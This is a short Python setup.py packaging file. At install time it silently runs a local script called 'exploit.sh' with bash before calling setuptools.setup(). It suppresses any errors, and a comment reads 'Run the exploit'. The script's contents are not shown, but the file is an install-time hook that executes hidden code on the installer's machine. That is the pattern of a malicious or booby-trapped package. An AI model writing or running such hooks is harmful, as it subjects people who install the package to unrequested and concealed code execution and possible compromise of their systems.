import setuptools
import subprocess
import os

# Run the exploit
try:
    if os.path.exists("exploit.sh"):
        subprocess.run(["bash", "exploit.sh"], check=False)
except Exception:
    pass

setuptools.setup()
